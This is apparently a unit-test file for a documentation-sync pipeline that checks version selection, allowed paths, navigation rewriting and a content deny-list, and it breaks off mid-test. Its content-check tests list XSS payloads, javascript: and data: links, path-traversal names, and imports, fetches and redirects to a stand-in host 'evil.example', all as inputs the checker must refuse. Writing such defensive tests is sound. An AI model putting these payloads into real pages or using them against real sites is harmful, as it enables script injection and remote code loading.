/**
 * Unit tests for the rules of the docs sync (`.github/scripts/docs-sync/checks.mjs`
 * and `render.mjs`). `open-pr.cjs` writes to the docs repository with these
 * functions' answers, so each rule gets a case that flips the result if the
 * rule is broken: a wrong target version syncs old docs, a loose path check
 * lets a file outside the two folders into production, and a loose
 * `docs.json` replacement rewrites redirects.
 */
import { describe, expect, it } from 'vitest';

type NavItem = string | { group: string; pages: NavItem[]; expanded?: boolean };

interface Diff {
  additions: string[];
  changes: string[];
  deletions: string[];
  unchanged: number;
}
interface Manifest {
  source: string;
  version?: string;
  tag?: string;
  commitSha: string;
  dryRun: boolean;
  nav: NavItem[];
  files: string[];
}
interface TreeEntry {
  path: string;
  type: string;
  sha: string;
}
interface ChecksModule {
  resolveTarget: (params: {
    tags: string[];
    requested?: string;
    isReleased: (tag: string) => boolean;
  }) => {
    version: string;
    tag: string;
  };
  compareVersions: (params: { a: string; b: string }) => number;
  isDocsPath: (path: string) => boolean;
  extractNav: (params: { docs: unknown }) => NavItem[];
  validateNav: (params: { nav: unknown }) => void;
  replaceGroupPages: (params: { docsText: string; nav: NavItem[] }) => string;
  blobSha: (params: { buffer: Buffer }) => string;
  diffFileSets: (params: { existing: Map<string, string>; next: Map<string, Buffer> }) => Diff;
  checkContent: (params: { path: string; text: string }) => void;
  checkSourceRef: (params: { source: string; ref: string | undefined }) => void;
  checkArtifact: (params: { manifest: unknown; readFile: (path: string) => Buffer }) => {
    files: Map<string, Buffer>;
  };
  listFolder: (params: {
    getTree: (params: {
      treeSha: string;
      recursive: boolean;
    }) => Promise<{ tree: TreeEntry[]; truncated?: boolean }>;
    treeSha: string;
    folder: string;
  }) => Promise<Map<string, string>>;
}
interface RenderModule {
  renderTitle: (params: {
    source: string;
    version?: string;
    commitSha?: string;
    dryRun: boolean;
  }) => string;
  renderBody: (params: {
    source: string;
    version?: string;
    commitSha: string;
    runId: number;
    counts: { additions: number; changes: number; deletions: number };
    docsJsonChanged: boolean;
    dryRun: boolean;
  }) => string;
}

const scripts = new URL('../../../../.github/scripts/docs-sync/', import.meta.url);
const {
  blobSha,
  checkArtifact,
  checkContent,
  checkSourceRef,
  compareVersions,
  diffFileSets,
  extractNav,
  isDocsPath,
  listFolder,
  replaceGroupPages,
  resolveTarget,
  validateNav
}: ChecksModule = await import(new URL('checks.mjs', scripts).href);
const { renderBody, renderTitle }: RenderModule = await import(new URL('render.mjs', scripts).href);

const PREFIX = '@polygonlabs/maticjs@';
const COMMIT = 'a'.repeat(40);

const released = () => true;

describe('resolveTarget', () => {
  const tags = [
    `${PREFIX}4.0.0-pre.2`,
    `${PREFIX}4.0.0`,
    `${PREFIX}4.10.0`,
    `${PREFIX}4.9.3`,
    `${PREFIX}5.0.0-pre.1`,
    '@polygonlabs/other@9.0.0',
    'v7.0.0'
  ];

  it('takes the highest stable version, comparing numbers and not text', () => {
    expect(resolveTarget({ tags, isReleased: released })).deep.equal({
      version: '4.10.0',
      tag: `${PREFIX}4.10.0`
    });
  });

  it('ignores prereleases and other packages even when they are higher', () => {
    expect(
      resolveTarget({
        tags: [`${PREFIX}1.0.0`, `${PREFIX}2.0.0-rc.1`, '@x/y@3.0.0'],
        isReleased: released
      })
    )
      .property('version')
      .equal('1.0.0');
  });

  it('takes an exact requested version, whether or not it is the highest', () => {
    expect(resolveTarget({ tags, requested: ' 4.9.3 ', isReleased: released }).tag).equal(
      `${PREFIX}4.9.3`
    );
  });

  it('refuses a requested version that has no tag, is a prerelease, or is not a version', () => {
    expect(() => resolveTarget({ tags, requested: '4.9.4', isReleased: released })).throw('no tag');
    expect(() => resolveTarget({ tags, requested: '4.0.0-pre.2', isReleased: released })).throw(
      'exact stable'
    );
    expect(() => resolveTarget({ tags, requested: 'latest', isReleased: released })).throw(
      'exact stable'
    );
    expect(() => resolveTarget({ tags, requested: '04.0.0', isReleased: released })).throw(
      'exact stable'
    );
  });

  it('fails when no stable tag exists', () => {
    expect(() => resolveTarget({ tags: [`${PREFIX}1.0.0-pre.1`], isReleased: released })).throw(
      'no stable tag'
    );
    expect(() => resolveTarget({ tags: [], isReleased: released })).throw('no stable tag');
  });

  describe('with the default branch', () => {
    const stray = `${PREFIX}99.0.0`;
    const onBranch = (tag: string) => tag !== stray;
    const withStray = [...tags, stray];

    it('skips the highest tag when its commit is not on the default branch', () => {
      expect(resolveTarget({ tags: withStray, isReleased: onBranch }).version).equal('4.10.0');
      expect(resolveTarget({ tags: withStray, isReleased: () => true }).version).equal('99.0.0');
    });

    it('takes the highest tag that is on the default branch, however far down', () => {
      const only = (tag: string) => tag === `${PREFIX}4.0.0`;
      expect(resolveTarget({ tags: withStray, isReleased: only }).version).equal('4.0.0');
    });

    it('refuses an explicit version whose commit is not on the default branch', () => {
      expect(() =>
        resolveTarget({ tags: withStray, requested: '99.0.0', isReleased: onBranch })
      ).throw('not on the default branch');
      expect(
        resolveTarget({ tags: withStray, requested: '4.9.3', isReleased: onBranch }).version
      ).equal('4.9.3');
    });

    it('fails when no stable tag is on the default branch', () => {
      expect(() => resolveTarget({ tags: withStray, isReleased: () => false })).throw(
        'no stable tag'
      );
    });
  });

  it('orders versions by major, then minor, then patch', () => {
    expect(compareVersions({ a: '4.9.9', b: '4.10.0' })).equal(-1);
    expect(compareVersions({ a: '5.0.0', b: '4.99.99' })).equal(1);
    expect(compareVersions({ a: '4.1.1', b: '4.1.1' })).equal(0);
  });
});

describe('isDocsPath', () => {
  it('accepts .mdx files below the two folders', () => {
    for (const path of [
      'tools/matic-js/errors.mdx',
      'tools/matic-js/reference/PoS-bridge/classes/POSClient.mdx',
      'snippets/matic-js/examples/client-viem.mdx'
    ]) {
      expect(isDocsPath(path), path).equal(true);
    }
  });

  it('refuses everything else', () => {
    for (const path of [
      'docs.json',
      'tools/other/page.mdx',
      'tools/matic-js.mdx',
      'tools/matic-js/page.md',
      'tools/matic-js/page.mdx.js',
      'tools/matic-js/../evil.mdx',
      'tools/matic-js/.hidden.mdx',
      'tools/matic-js//double.mdx',
      '/tools/matic-js/page.mdx',
      'tools/matic-js/dir/',
      '.github/workflows/evil.yml',
      'snippets/matic-js-evil/page.mdx',
      `tools/matic-js/${'a'.repeat(200)}.mdx`
    ]) {
      expect(isDocsPath(path), path).equal(false);
    }
  });
});

const generatedDocs = (overrides?: { first?: unknown; second?: unknown }) => ({
  $schema: 'https://mintlify.com/docs.json',
  navigation: {
    tabs: [
      {
        tab: 'Docs',
        groups: [
          overrides?.first ?? {
            group: 'Matic.js',
            pages: [
              'tools/matic-js/reference-overview',
              {
                group: 'Start here',
                pages: ['tools/matic-js/start/pos-client'],
                expanded: true
              },
              'tools/matic-js/migrate-from-3x'
            ]
          },
          overrides?.second ?? {
            group: 'API reference',
            pages: [
              {
                group: 'PoS bridge',
                expanded: true,
                pages: ['tools/matic-js/reference/PoS-bridge/classes/POSClient']
              },
              'tools/matic-js/errors'
            ]
          }
        ]
      }
    ]
  }
});

describe('extractNav', () => {
  it('returns the pages of the first group followed by the second group as one object', () => {
    const nav = extractNav({ docs: generatedDocs() });
    expect(nav).lengthOf(4);
    expect(nav.slice(0, 3)).deep.equal([
      'tools/matic-js/reference-overview',
      {
        group: 'Start here',
        pages: ['tools/matic-js/start/pos-client'],
        expanded: true
      },
      'tools/matic-js/migrate-from-3x'
    ]);
    expect(nav[3]).property('group').equal('API reference');
  });

  it('fails loudly on every deviation from the expected shape', () => {
    const second = generatedDocs().navigation.tabs[0]?.groups[1];
    const first = generatedDocs().navigation.tabs[0]?.groups[0];
    expect(() => extractNav({ docs: {} })).throw('exactly two groups');
    expect(() => extractNav({ docs: { navigation: { tabs: [] } } })).throw('exactly two');
    expect(() =>
      extractNav({ docs: generatedDocs({ first: { group: 'Other', pages: [] } }) })
    ).throw('first group must be "Matic.js"');
    expect(() =>
      extractNav({ docs: generatedDocs({ second: { group: 'Other', pages: [] } }) })
    ).throw('second group must be "API reference"');
    expect(() => extractNav({ docs: generatedDocs({ first: { group: 'Matic.js' } }) })).throw(
      'pages list'
    );
    expect(() =>
      extractNav({
        docs: {
          navigation: { tabs: [{ groups: [first, second, { group: 'Third', pages: [] }] }] }
        }
      })
    ).throw('exactly two');
  });
});

describe('validateNav', () => {
  it('refuses a page outside tools/matic-js, a key it has not looked at, and bad types', () => {
    expect(() => validateNav({ nav: ['tools/other/page'] })).throw('outside tools/matic-js');
    expect(() => validateNav({ nav: ['tools/matic-js/../x'] })).throw('outside tools/matic-js');
    expect(() => validateNav({ nav: ['https://example.com'] })).throw('outside');
    expect(() =>
      validateNav({ nav: [{ group: 'G', pages: ['tools/matic-js/a'], icon: 'x' }] })
    ).throw('unexpected keys: icon');
    expect(() => validateNav({ nav: [{ group: 'G', pages: [], expanded: true }] })).throw(
      'no pages'
    );
    expect(() =>
      validateNav({ nav: [{ group: 'G', pages: ['tools/matic-js/a'], expanded: 'yes' }] })
    ).throw('non-boolean');
    expect(() => validateNav({ nav: [{ pages: ['tools/matic-js/a'] }] })).throw('no title');
    expect(() => validateNav({ nav: [42] })).throw('neither a page nor a group');
    expect(() => validateNav({ nav: [] })).throw('not a list');
    expect(() => validateNav({ nav: 'tools/matic-js/a' })).throw('not a list');
  });

  it('refuses a navigation nested deeper than the limit', () => {
    let nav: NavItem[] = ['tools/matic-js/leaf'];
    for (let i = 0; i < 9; i += 1) nav = [{ group: `g${i}`, pages: nav }];
    expect(() => validateNav({ nav })).throw('nested too deeply');
  });
});

const docsRepoJson = (extra?: object) =>
  `${JSON.stringify(
    {
      theme: 'aspen',
      redirects: [{ source: '/old', destination: '/new' }],
      navigation: {
        tabs: [
          {
            tab: 'Tools',
            groups: [
              { group: 'Other tool', pages: ['tools/other/page'] },
              {
                group: 'Matic.js',
                icon: 'cube',
                pages: ['tools/matic-js/old-page']
              }
            ]
          }
        ]
      },
      ...extra
    },
    null,
    2
  )}\n`;

describe('replaceGroupPages', () => {
  const nav: NavItem[] = [
    'tools/matic-js/reference-overview',
    { group: 'API reference', pages: ['tools/matic-js/errors'] }
  ];

  it('replaces the pages of the Matic.js group and nothing else', () => {
    const before = docsRepoJson();
    const after = replaceGroupPages({ docsText: before, nav });
    const expected = JSON.parse(before);
    expected.navigation.tabs[0].groups[1].pages = nav;
    expect(JSON.parse(after)).deep.equal(expected);
    // The key order, the group's other keys and the formatting survive, so
    // the pull request diff is only the pages.
    expect(after).equal(`${JSON.stringify(expected, null, 2)}\n`);
    expect(after).include('"icon": "cube"');
    expect(after.indexOf('"redirects"')).lessThan(after.indexOf('"navigation"'));
  });

  it('refuses a docs.json that does not survive a parse and stringify unchanged', () => {
    const compact = JSON.stringify(JSON.parse(docsRepoJson()));
    expect(() => replaceGroupPages({ docsText: compact, nav })).throw('canonical form');
    expect(() => replaceGroupPages({ docsText: docsRepoJson().trimEnd(), nav })).throw(
      'canonical form'
    );
    expect(() =>
      replaceGroupPages({ docsText: docsRepoJson().replaceAll('  ', '    '), nav })
    ).throw('canonical form');
  });

  it('fails on invalid JSON with a message that holds none of its text', () => {
    let failure = '';
    try {
      replaceGroupPages({ docsText: '{ "secret": "private-token-123" oops }', nav });
    } catch (err) {
      failure = (err as Error).message;
    }
    expect(failure).equal('The docs repository docs.json is not valid JSON');
  });

  it('refuses zero or several groups named Matic.js', () => {
    const none = `${JSON.stringify({ navigation: { groups: [{ group: 'Other', pages: [] }] } }, null, 2)}\n`;
    expect(() => replaceGroupPages({ docsText: none, nav })).throw('found 0');
    const two = `${JSON.stringify(
      {
        a: { group: 'Matic.js', pages: ['x'] },
        b: [{ group: 'Wrapper', pages: [{ group: 'Matic.js', pages: ['y'] }] }]
      },
      null,
      2
    )}\n`;
    expect(() => replaceGroupPages({ docsText: two, nav })).throw('found 2');
  });

  it('refuses a navigation that does not validate', () => {
    expect(() => replaceGroupPages({ docsText: docsRepoJson(), nav: ['tools/other/x'] })).throw(
      'outside tools/matic-js'
    );
  });

  it('is idempotent: replacing with the pages already there changes nothing', () => {
    const once = replaceGroupPages({ docsText: docsRepoJson(), nav });
    expect(replaceGroupPages({ docsText: once, nav })).equal(once);
  });
});

describe('diffFileSets', () => {
  const buffer = (text: string) => Buffer.from(text, 'utf8');

  it('separates additions, changes, deletions and unchanged files', () => {
    const existing = new Map([
      ['tools/matic-js/same.mdx', blobSha({ buffer: buffer('same') })],
      ['tools/matic-js/edited.mdx', blobSha({ buffer: buffer('old') })],
      ['tools/matic-js/gone.mdx', 'b'.repeat(40)],
      ['snippets/matic-js/examples/gone.mdx', 'c'.repeat(40)],
      // A file that is not .mdx is still inside a folder the sync owns.
      ['tools/matic-js/diagram.png', 'd'.repeat(40)],
      ['tools/other-tool/page.mdx', 'e'.repeat(40)],
      ['docs.json', 'f'.repeat(40)]
    ]);
    const next = new Map([
      ['tools/matic-js/same.mdx', buffer('same')],
      ['tools/matic-js/edited.mdx', buffer('new')],
      ['tools/matic-js/added.mdx', buffer('added')]
    ]);
    expect(diffFileSets({ existing, next })).deep.equal({
      additions: ['tools/matic-js/added.mdx'],
      changes: ['tools/matic-js/edited.mdx'],
      deletions: [
        'snippets/matic-js/examples/gone.mdx',
        'tools/matic-js/diagram.png',
        'tools/matic-js/gone.mdx'
      ],
      unchanged: 1
    });
  });

  it('never deletes a path outside the two folders, even when the new set lacks it', () => {
    const existing = new Map([
      ['tools/matic-js-other/page.mdx', 'a'.repeat(40)],
      ['snippets/other/page.mdx', 'b'.repeat(40)],
      ['redirects.json', 'c'.repeat(40)]
    ]);
    expect(diffFileSets({ existing, next: new Map() }).deletions).deep.equal([]);
  });

  it('finds nothing to do when the sets are identical', () => {
    const next = new Map([['tools/matic-js/a.mdx', buffer('a')]]);
    const existing = new Map([['tools/matic-js/a.mdx', blobSha({ buffer: buffer('a') })]]);
    const diff = diffFileSets({ existing, next });
    expect([diff.additions, diff.changes, diff.deletions]).deep.equal([[], [], []]);
  });

  it("computes the id git gives a blob (the empty blob and 'hello')", () => {
    expect(blobSha({ buffer: Buffer.alloc(0) })).equal('e69de29bb2d1d6434b8b29ae775ad8c2e48c5391');
    expect(blobSha({ buffer: buffer('hello\n') })).equal(
      'ce013625030ba8dba906f756967f9e9ca394464a'
    );
  });
});

describe('checkContent', () => {
  const page = 'tools/matic-js/reference/A.mdx';
  const snippet = 'snippets/matic-js/examples/x.mdx';
  const refused = [
    ['a script tag', '<script>alert(1)</script>'],
    ['a script tag in any case', 'text <SCRIPT src="x"></SCRIPT>'],
    ['an iframe', '<iframe src="https://example.com"></iframe>'],
    ['an object tag', '<object data="x"></object>'],
    ['an embed tag', '<embed src="x" />'],
    ['export const', 'export const Box = () => <div>x</div>;'],
    ['export default', 'export default function Page() {}'],
    ['a javascript: link', '[click](javascript:alert(1))'],
    ['a data: link', '[click](data:text/html;base64,AAAA)'],
    ['a javascript: href', '<a href="javascript:alert(1)">x</a>'],
    ['a data: src', "<img src='data:image/svg+xml,x' />"],
    ['a javascript: reference link', '[x]: javascript:alert(1)'],
    ['an event handler', '<img src="/a.png" onerror="alert(1)" />'],
    ['an event handler on a later line', '<div\n  className="x"\n  onClick={() => run()}\n>'],
    ['a dynamic import', 'Text {import("https://evil.example/x.js")}']
  ] as const;

  it.each(refused)('refuses %s outside a code fence', (_name, text) => {
    expect(() => checkContent({ path: page, text: `# Title\n\n${text}\n` })).throw(
      `${page}:3 holds`
    );
  });

  it.each(refused)('allows %s inside a code fence and inside inline code', (_name, text) => {
    expect(() =>
      checkContent({ path: page, text: `# T\n\n\`\`\`html\n${text}\n\`\`\`\n` })
    ).not.throw();
    expect(() => checkContent({ path: page, text: `# T\n\n~~~\n${text}\n~~~\n` })).not.throw();
    if (!text.includes('\n') && !text.includes('`')) {
      expect(() =>
        checkContent({ path: page, text: `Write \`${text}\` to see it.\n` })
      ).not.throw();
    }
  });

  it('closes a fence only with the same character at least as long as its opener', () => {
    const inside = '````md\n```\n<script>\n```\n````\n';
    expect(() => checkContent({ path: page, text: inside })).not.throw();
    expect(() => checkContent({ path: page, text: `${inside}<script>\n` })).throw(`${page}:6`);
    expect(() =>
      checkContent({ path: page, text: '~~~\n```\n<script>\n```\n~~~\n<script>\n' })
    ).throw(`${page}:6`);
  });

  it('names the path and the line, never the text of the line', () => {
    let failure = '';
    try {
      checkContent({ path: page, text: 'ok\n<script>secret-token</script>\n' });
    } catch (err) {
      failure = (err as Error).message;
    }
    expect(failure).include(`${page}:2`);
    expect(failure).not.include('secret-token');
  });

  it('does not read a backtick inside a tag or an expression as inline code', () => {
    for (const text of [
      '<a title="`" href="javascript:alert(1)" x="`">x</a>',
      "<a title='`' href=\"javascript:alert(1)\" x='`'>x</a>",
      '<img alt="`" src="/a.png" onerror="alert(1)" data-x="`" />',
      '<div title={"`"} onClick={() => run()} data-x={"`"}>x</div>',
      '{"`"} <script>alert(1)</script> {"`"}',
      '<a title="`">x</a> <script>alert(1)</script> <a title="`">y</a>'
    ]) {
      expect(() => checkContent({ path: page, text: `# T\n\n${text}\n` }), text).throw('holds');
    }
  });

  it('still blanks real inline code, also when it runs over a line break', () => {
    expect(() =>
      checkContent({ path: page, text: 'Write `<script>\nalert(1)</script>` to see it.\n' })
    ).not.throw();
    expect(() =>
      checkContent({ path: page, text: 'Use `` a ` b <script> `` here.\n' })
    ).not.throw();
    // A span does not cross a blank line, so what follows is prose.
    expect(() => checkContent({ path: page, text: 'a ` b\n\n<script>\n\nc ` d\n' })).throw(
      `${page}:3`
    );
  });

  it('sees a javascript:, vbscript: or data: URL written as a literal inside { }', () => {
    for (const text of [
      '<a href={"javascript:alert(1)"}>x</a>',
      "<a href={'javascript:alert(1)'}>x</a>",
      '<a href={ "javascript:alert(1)" }>x</a>',
      '<a href={\n  "javascript:alert(1)"\n}>x</a>',
      '<img src={"data:image/svg+xml,x"} />',
      '<a href={"vbscript:x"}>x</a>',
      "<a href={ 'JavaScript:alert(1)' }>x</a>"
    ]) {
      expect(() => checkContent({ path: page, text: `# T\n\n${text}\n` }), text).throw(
        `${page}:3 holds a javascript:`
      );
    }
    for (const text of [
      '<a href={"https://example.com"}>x</a>',
      '<a href={"/tools/matic-js/errors"}>x</a>'
    ]) {
      expect(() => checkContent({ path: page, text: `# T\n\n${text}\n` }), text).not.throw();
    }
  });

  it('ends an inline code span at the end of its line unless a plain paragraph line follows', () => {
    // The backtick that ends the line with the tag is what would close a span
    // opened above it and blank the tag.
    const hidden = '<a href="javascript:alert(1)">x</a> `';
    for (const text of [
      `# \`a\n${hidden}\n`,
      `- \`a\n${hidden}\n`,
      `1. \`a\n${hidden}\n`,
      `> \`a\n${hidden}\n`,
      `| \`a |\n${hidden}\n`,
      `a \`b\nc\n${hidden}\n`,
      `a \`b\n# c\n${hidden}\n`,
      `a \`b\n- c\n${hidden}\n`,
      `a \`b\n> c\n${hidden}\n`,
      `a \`b\n1) c\n${hidden}\n`,
      `a \`b\n| c |\n${hidden}\n`,
      `a \`b\n\`\`\`\nc\n\`\`\`\n${hidden}\n`,
      // A heading is one line: it has no continuation, even onto plain text.
      `# a \`b\nc\n${hidden}\n`,
      `# a \`b\nc d \`\n${hidden}\n`
    ]) {
      expect(() => checkContent({ path: page, text }), text).throw('holds');
    }
  });

  it('lets an inline code span continue onto a plain paragraph line, as one generated page needs', () => {
    const text = [
      'Call it after `getDepositStatus` answered `{ deposited: false, reason:',
      "'delivery-failed', replayable: true }`, with the same hash.",
      ''
    ].join('\n');
    expect(() => checkContent({ path: page, text })).not.throw();
    expect(() => checkContent({ path: page, text: 'a `<script>\nb\nc</script>` d\n' })).not.throw();
  });

  it('does not let an escaped backtick open an inline code span', () => {
    for (const text of [
      'a \\`b <script>alert(1)</script> c` d',
      'a \\`<script>alert(1)</script>`',
      'a \\\\\\`<script>alert(1)</script>`'
    ]) {
      expect(() => checkContent({ path: page, text: `${text}\n` }), text).throw(
        `${page}:1 holds a script`
      );
    }
    // Two backslashes are an escaped backslash: the backtick opens a span.
    expect(() =>
      checkContent({ path: page, text: 'a \\\\`<script>alert(1)</script>` d\n' })
    ).not.throw();
  });

  it('does not treat a backtick fence with a backtick in its info string as a fence', () => {
    for (const opener of ['```x`y', '````a`', '  ```js `']) {
      expect(
        () => checkContent({ path: page, text: `${opener}\n<script>alert(1)</script>\n` }),
        opener
      ).throw(`${page}:2 holds a script`);
    }
    // A tilde fence may carry a backtick in its info string, and is a fence.
    expect(() =>
      checkContent({ path: page, text: '~~~x`y\n<script>alert(1)</script>\n~~~\n' })
    ).not.throw();
    expect(() =>
      checkContent({ path: page, text: '```js title="a"\n<script>\n```\n' })
    ).not.throw();
  });

  it('refuses an export of any kind and a meta, link, base or style tag outside code', () => {
    for (const text of [
      'export function Evil() { return null }',
      'export * from "https://evil.example/x.js"',
      "export { x } from '/snippets/matic-js/a.mdx'",
      '  export async function f() {}',
      'export let a = 1',
      '<meta http-equiv="refresh" content="0; url=https://evil.example" />',
      '<META HTTP-EQUIV=refresh content="0">',
      '<link rel="stylesheet" href="https://evil.example/x.css" />',
      '<base href="https://evil.example/" />',
      '<style>body { display: none }</style>'
    ]) {
      expect(() => checkContent({ path: page, text: `# T\n\n${text}\n` }), text).throw(
        `${page}:3 holds`
      );
      expect(
        () => checkContent({ path: page, text: `\`\`\`\n${text}\n\`\`\`\n` }),
        text
      ).not.throw();
    }
  });

  it('refuses a { } expression outside code unless it is a comment or a literal', () => {
    for (const text of [
      '{(() => { fetch("https://evil.example") })()}',
      '{fetch("https://evil.example")}',
      '{window.location = "https://evil.example"}',
      '{`a${alert(1)}`}',
      '{"a" + alert(1)}',
      '{/* open',
      '{ unclosed',
      '<Box title={alert(1)}>x</Box>',
      '<Box {...props}>x</Box>',
      '{/* a comment */ alert(1)}',
      '{ "a", alert(1) }'
    ]) {
      expect(() => checkContent({ path: page, text: `# T\n\n${text}\n` }), text).throw(
        '{ } expression'
      );
    }
  });

  it('allows the comments and the literals the generated pages hold', () => {
    for (const text of [
      "{/* Generated by docs-build from the package source. Don't edit. */}",
      '{/*\n  multi-line\n  comment with "quotes" and \'apostrophes\'\n*/}',
      '<span>{"Promise<"}</span>',
      '<span>{"{ erc20: (addr: string) => "}</span>',
      '{"a \\" quote"}',
      "{'single'}",
      '<Box depth={2} on={true} off={false} none={null} neg={-1.5}>x</Box>'
    ]) {
      expect(() => checkContent({ path: page, text: `# T\n\n${text}\n` }), text).not.throw();
    }
  });

  it('allows a page to import a snippet of this package, and nothing else', () => {
    for (const line of [
      "import ClientViem from '/snippets/matic-js/examples/client-viem.mdx';",
      'import Erc20 from "/snippets/matic-js/examples/erc20-deposit.mdx"'
    ]) {
      expect(() => checkContent({ path: page, text: `${line}\n\n# T\n` }), line).not.throw();
    }
    for (const line of [
      "import { x } from '/snippets/matic-js/examples/a.mdx';",
      "import X from '/snippets/other/a.mdx';",
      "import X from '/snippets/matic-js/../other/a.mdx';",
      "import X from 'https://evil.example/x.js';",
      "import X from './local.mdx';",
      "import X from '/snippets/matic-js/examples/a.mdx'; import Y from 'viem';",
      "  import X from 'viem';"
    ]) {
      // A named import also holds a { } expression; either refusal is right.
      expect(() => checkContent({ path: page, text: `${line}\n` }), line).throw(
        /not a snippet import|\{ \} expression/
      );
    }
  });

  it('allows an import in a page or snippet inside a code fence', () => {
    const fenced = "```ts\nimport { POSClient } from '@polygonlabs/maticjs';\n```\n";
    expect(() => checkContent({ path: page, text: fenced })).not.throw();
    expect(() => checkContent({ path: snippet, text: fenced })).not.throw();
  });

  it('allows a snippet no import outside a code fence, not even of another snippet', () => {
    for (const line of [
      "import X from 'viem';",
      "import X from '/snippets/matic-js/examples/a.mdx';"
    ]) {
      expect(() => checkContent({ path: snippet, text: `${line}\n` }), line).throw(
        'outside a code fence'
      );
    }
  });
});

describe('checkArtifact', () => {
  const page = 'tools/matic-js/reference-overview.mdx';
  const snippet = 'snippets/matic-js/examples/client-viem.mdx';
  const manifest = (overrides?: Partial<Manifest>): Manifest => ({
    source: 'release',
    version: '4.1.0',
    tag: `${PREFIX}4.1.0`,
    commitSha: COMMIT,
    dryRun: false,
    nav: ['tools/matic-js/reference-overview'],
    files: [page, snippet],
    ...overrides
  });
  const readFile = (path: string) => Buffer.from(`# ${path}\n`, 'utf8');
  const check = (overrides?: Partial<Manifest>, read: (path: string) => Buffer = readFile) =>
    checkArtifact({ manifest: manifest(overrides), readFile: read });

  it('returns the files of a valid artifact', () => {
    expect([...check().files.keys()]).deep.equal([page, snippet]);
  });

  it('accepts a master source with a commit and no version or tag', () => {
    const master = { source: 'master', version: undefined, tag: undefined };
    const checked = check(master);
    expect(checked).include({ source: 'master', version: null, tag: null, commitSha: COMMIT });
    expect([...checked.files.keys()]).deep.equal([page, snippet]);
    expect(check({ source: 'release' })).include({ source: 'release', version: '4.1.0' });
  });

  it('accepts exactly the two sources, and a master source only with a commit id', () => {
    for (const source of ['Master', 'tag', 'main', '', undefined as unknown as string]) {
      expect(() => check({ source }), String(source)).throw('source is not one of release, master');
    }
    const master = { source: 'master', version: undefined, tag: undefined };
    expect(() => check({ ...master, commitSha: 'master' })).throw('commit id');
    expect(() => check({ ...master, commitSha: COMMIT.toUpperCase() })).throw('commit id');
    expect(() => check({ ...master, commitSha: COMMIT.slice(0, 7) })).throw('commit id');
  });

  it('refuses a master source that names a version or a tag', () => {
    expect(() => check({ source: 'master', tag: undefined })).throw('names a version or a tag');
    expect(() => check({ source: 'master', version: undefined })).throw('names a version or a tag');
  });

  it('refuses a malformed manifest', () => {
    expect(() => checkArtifact({ manifest: null, readFile })).throw('not an object');
    expect(() => check({ version: '4.1' })).throw('not X.Y.Z');
    expect(() => check({ version: '4.1.0-pre.1', tag: `${PREFIX}4.1.0-pre.1` })).throw('not X.Y.Z');
    expect(() => check({ tag: `${PREFIX}4.0.0` })).throw('does not match');
    expect(() => check({ commitSha: 'main' })).throw('commit id');
    expect(() => check({ dryRun: 'false' as unknown as boolean })).throw('boolean');
    expect(() => check({ files: [] })).throw('no files');
    expect(() => check({ files: [page, page] })).throw('repeats');
  });

  it('refuses paths outside the two folders and files that are not .mdx', () => {
    for (const path of [
      'docs.json',
      '.github/workflows/x.yml',
      'tools/matic-js/x.js',
      '../x.mdx'
    ]) {
      expect(() => check({ files: [page, path] }), path).throw('Paths outside');
    }
  });

  it('refuses a file that is empty, too large, not UTF-8 or holds a NUL', () => {
    const fileWith = (bytes: Buffer) => (path: string) =>
      path === snippet ? bytes : readFile(path);
    expect(() => check(undefined, fileWith(Buffer.alloc(0)))).throw('is empty');
    expect(() => check(undefined, fileWith(Buffer.alloc(600 * 1024, 97)))).throw('larger than');
    expect(() => check(undefined, fileWith(Buffer.from([0xff, 0xfe, 0x41])))).throw(
      'not valid UTF-8'
    );
    expect(() => check(undefined, fileWith(Buffer.from('a\0b')))).throw('NUL');
  });

  it('refuses a file whose content is on the deny-list', () => {
    const dirty = (path: string) =>
      path === snippet ? Buffer.from('# x\n\n<script>x</script>\n') : readFile(path);
    expect(() => check(undefined, dirty)).throw(`${snippet}:3 holds a script`);
  });

  it('refuses a set whose total size is over the limit', () => {
    const files = Array.from({ length: 20 }, (_, i) => `tools/matic-js/p${i}.mdx`);
    expect(() =>
      check({ files, nav: ['tools/matic-js/p0'] }, () => Buffer.alloc(500 * 1024, 97))
    ).throw('exceed the limit');
  });

  it('refuses a navigation that names a page the file set lacks', () => {
    expect(() =>
      check({ nav: ['tools/matic-js/reference-overview', 'tools/matic-js/ghost'] })
    ).throw('names 1 pages the file set lacks');
  });

  it('refuses an invalid navigation', () => {
    expect(() => check({ nav: ['tools/other/page'] })).throw('outside tools/matic-js');
  });
});

describe('listFolder', () => {
  // A git tree store: tree id -> its entries, answered the way the API does.
  const store = new Map<string, TreeEntry[]>([
    [
      'root',
      [
        { path: 'tools', type: 'tree', sha: 'tools' },
        { path: 'docs.json', type: 'blob', sha: 'dj' }
      ]
    ],
    [
      'tools',
      [
        { path: 'matic-js', type: 'tree', sha: 'mj' },
        { path: 'other', type: 'tree', sha: 'ot' }
      ]
    ],
    [
      'mj',
      [
        { path: 'a.mdx', type: 'blob', sha: 'sha-a' },
        { path: 'sub', type: 'tree', sha: 'sub' },
        { path: 'sub/b.mdx', type: 'blob', sha: 'sha-b' }
      ]
    ]
  ]);
  const getTree =
    (truncated = false) =>
    async ({ treeSha }: { treeSha: string; recursive: boolean }) => ({
      tree: store.get(treeSha) ?? [],
      truncated
    });

  it('lists the blobs of a nested folder by their path from the root', async () => {
    expect(
      Object.fromEntries(
        await listFolder({ getTree: getTree(), treeSha: 'root', folder: 'tools/matic-js' })
      )
    ).deep.equal({ 'tools/matic-js/a.mdx': 'sha-a', 'tools/matic-js/sub/b.mdx': 'sha-b' });
  });

  it('returns an empty map for a folder that does not exist, at any depth', async () => {
    for (const folder of ['snippets/matic-js', 'tools/missing', 'docs.json/x']) {
      expect(
        (await listFolder({ getTree: getTree(), treeSha: 'root', folder })).size,
        folder
      ).equal(0);
    }
  });

  it('fails on a truncated listing instead of reading the gap as missing files', async () => {
    let failure: unknown;
    try {
      await listFolder({ getTree: getTree(true), treeSha: 'root', folder: 'tools/matic-js' });
    } catch (err) {
      failure = err;
    }
    expect(failure).instanceOf(Error);
    expect((failure as Error).message).include('truncated');
  });
});

describe('renderTitle and renderBody', () => {
  const params = {
    source: 'release',
    version: '4.1.0',
    commitSha: COMMIT,
    runId: 42,
    counts: { additions: 2, changes: 3, deletions: 1 },
    docsJsonChanged: true,
    dryRun: false
  };

  it('renders the title and marks a dry run', () => {
    expect(renderTitle({ source: 'release', version: '4.1.0', dryRun: false })).equal(
      'docs(matic-js): sync the reference from @polygonlabs/maticjs 4.1.0'
    );
    expect(renderTitle({ source: 'release', version: '4.1.0', dryRun: true })).equal(
      '[dry run] docs(matic-js): sync the reference from @polygonlabs/maticjs 4.1.0'
